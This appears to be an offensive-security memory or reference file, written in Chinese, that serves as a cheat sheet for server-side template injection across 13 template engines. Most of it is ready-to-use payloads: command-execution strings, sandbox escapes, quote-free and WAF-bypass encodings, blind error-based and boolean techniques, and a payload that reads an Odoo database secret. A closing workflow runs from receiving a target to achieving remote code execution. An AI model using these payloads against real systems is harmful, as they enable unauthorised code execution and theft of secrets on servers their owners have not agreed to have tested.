---
name: ssti-deep-matrix-v1
description: SSTI深度矩阵v1.0 — 13引擎RCE Payload速查+沙盒逃逸CVE-2025-27516+无引号Payload Brumens 2025+盲SSTI Error-based(PortSwigger年度#1)+新型场景
metadata:
  type: reference
  category: web-attack
  priority: P0
  node_type: memory
  originSessionId: a3d76ff6-f03a-44d7-841c-a6e7da8add5b
---

# SSTI深度矩阵 v1.0

## 全引擎RCE Payload速查（13引擎）

| 引擎 | 指纹检测 | RCE Payload |
|------|---------|------------|
| **Jinja2 (Python)** | `{{7*'7'}}`→7777777 | `{{ cycler.__init__.__globals__.os.popen('id').read() }}` |
| **Twig (PHP)** | `{{7*'7'}}`→49 | `{{ ['id']\|map('system')\|join }}` |
| **FreeMarker (Java)** | `${7*7}`→49 | `<#assign ex="freemarker.template.utility.Execute"?new()> ${ex("id")}` |
| **Thymeleaf (Java)** | `#{7*7}`→49 | `__${new java.util.Scanner(T(java.lang.Runtime).getRuntime().exec("id").getInputStream()).next()}__::.x` |
| **Velocity (Java)** | `#set($x=7*7)$x`→49 | `#set($e="e")$e.getClass().forName("java.lang.Runtime").getMethod("getRuntime",null).invoke(null,null).exec("id")` |
| **Smarty (PHP)** | `{7*7}`→49 | `{system('id')}` |
| **Mako (Python)** | `${7*7}`→49 | `${self.module.cache.util.os.popen('id').read()}` |
| **ERB (Ruby)** | `<%=7*7%>`→49 | `<%= \`whoami\` %>` / `<%= system('id') %>` |
| **Pug (Node.js)** | `#{7*7}`→49 | `#{global.process.mainModule.require('child_process').execSync('id')}` |
| **EJS (Node.js)** | `<%=7*7%>`→49 | 注入outputFunctionName设置 |
| **Nunjucks (Node.js)** | `{{7*7}}`→49 | `{{range.constructor("return global.process.mainModule.require('child_process').execSync('id')")()}}` |
| **Handlebars (Node.js)** | `{{7*7}}`→49 | 原型污染注入 |
| **Blade (PHP/Laravel)** | `{{7*7}}`→49 | `{{passthru('id')}}` |

## 指纹识别探测矩阵

| Payload | Jinja2 | Twig | Mako | ERB | FreeMarker | Smarty |
|---------|--------|------|------|-----|-----------|--------|
| `{{7*7}}` | 49 | 49 | N/A | N/A | N/A | N/A |
| `${7*7}` | N/A | N/A | 49 | N/A | 49 | N/A |
| `{7*7}` | N/A | N/A | N/A | N/A | N/A | 49 |
| `<%=7*7%>` | N/A | N/A | N/A | 49 | N/A | N/A |
| `{{7*'7'}}` | **7777777** | 49 | Error | Error | N/A | N/A |

**通用探测Polyglot:** `(1/0).zxy.zxy` → Python: ZeroDivisionError | PHP: Division by zero | Java: / by zero

## 沙盒逃逸高级技巧

### Jinja2四件套
```python
lipsum.__globals__['os'].popen('id').read()
cycler.__init__.__globals__.os.popen('id').read()
joiner.__init__.__globals__.__builtins__['eval']("__import__('os').popen('id').read()")
namespace.__init__.__globals__.__builtins__['exec']("import os;print(os.popen('id').read())")
```

### CVE-2025-27516 — |attr过滤器沙盒绕过（Jinja2 < 3.1.6）
```python
{{ "test"|attr("\x5f\x5fformat\x5f\x5f")("") }}
```

### FreeMarker ProtectionDomain类加载器链
```freemarker
<#assign classloader=object?api.class.protectionDomain.classLoader>
<#assign ru=classloader.loadClass("freemarker.template.utility.Execute")>
${ru?new()("id")}
```

### Thymeleaf Spring Boot 3.x绕过（modzero 2025）
```
# Spring Boot 3屏蔽了java.*/org.springframework.*等包
# 但org.apache.commons.lang3.reflect.MethodUtils未被阻断:
Referer: '+${"".class.forName("org.apache.commons.lang3.reflect.MethodUtils")
  .invokeMethod(...invokeStaticMethod(..."java.lang.Runtime","getRuntime"),"exec","whoami")}'
```

## 无引号Payload矩阵（Brumens 2025）

| 引擎 | 技术 | Payload |
|------|------|---------|
| Jinja2 | 全局字符串索引 | `self.__init__.__globals__.__str__()[1786:1788]` |
| Twig | block+_charset | `{%block U%}id000passthru...` |
| Smarty | chr+cat修饰符 | `{chr(105)\|cat:chr(100)}` → "id" |
| FreeMarker | lower_abc函数 | `(6?lower_abc+18?lower_abc+...)?new()(...)` |
| Mako | chr循环组合 | `${str().join(chr(i)for(i)in[105,100])}` |

## 盲SSTI利用

**Error-Based侧信道（Korchagin 2025, PortSwigger年度第一技术）：**
```python
# 执行结果塞入错误消息
{{ "".__class__.__mro__[1].__subclasses__()[138].__init__.__globals__['getattr'](
    "", __import__("os").popen("id").read()
) }}
# → 500错误中包含 uid=1000(user)

# Boolean-Based通过HTTP状态码（比Time-based快数倍）
{{ 1 / (__import__('os').popen('id').read()[0]=='r') }}
# 条件真→1/1=200, 条件假→1/0=500
```

## WAF绕过矩阵

| 绕过目标 | 技术 | Payload |
|---------|------|---------|
| `.`被禁 | 下标语法 | `obj['attr']` 或 `\|attr('attr')` |
| `_`被禁 | Hex编码 | `\x5f\x5fglobals\x5f\x5f` |
| 引号被禁 | request.args | `request.args.param\|attr(request.args.p)` |
| `{{ }}`被禁 | `{% %}` if块 | `{% if 1==1 %}...` 盲SSTI |
| 下划线+关键词全禁 | Hex全编码链 | `request\|attr('\x5f\x5fglobals\x5f\x5f')...` |

## 新型SSTI场景（2025-2026）

| 场景 | 案例 | Payload |
|------|------|---------|
| Email模板 | Fides CVE-2024-45053(CVSS 9.1) | Jinja2邮件模板→RCE |
| PDF生成 | Yeti CVE-2024-46507 | 用户名`{{7*7}}`→PDF含49 |
| LLM Prompt | LangChain CVE-2025-68664 | template_format="jinja2"→SSTI→RCE |
| 报表引擎 | OpenMetadata(CVSS 9.1) | FreeMarker报表模板注入 |
| Odoo Email | 2025披露 | `{{ object.env['ir.config_parameter'].sudo().get_param('database.secret') }}` |

**Why:** SSTI是2025年增长最快的漏洞类型之一。13种引擎各有独特RCE路径，沙盒逃逸技术持续演进（CVE-2025-27516）。盲SSTI Error-based外带被PortSwigger评为年度第一技术。无引号Payload使WAF绕过更隐蔽。
**How to apply:** 收到目标→P0-15 SSTI检测→{{7*7}}指纹识别→查此矩阵选对应引擎Payload→沙盒逃逸→RCE

## 关联知识
- [[six-vuln-master-reference-v1]] — 六大漏洞总纲+跨漏洞组合链
- [[ssti-full-exploitation-skill]] — SSTI全引擎RCE v1.0
- [[vulnerability-chaining-master]] — 漏洞组合拳总纲
- [[waf-bypass-webshell-evasion-skill]] — WAF绕过（含SSTI WAF绕过）
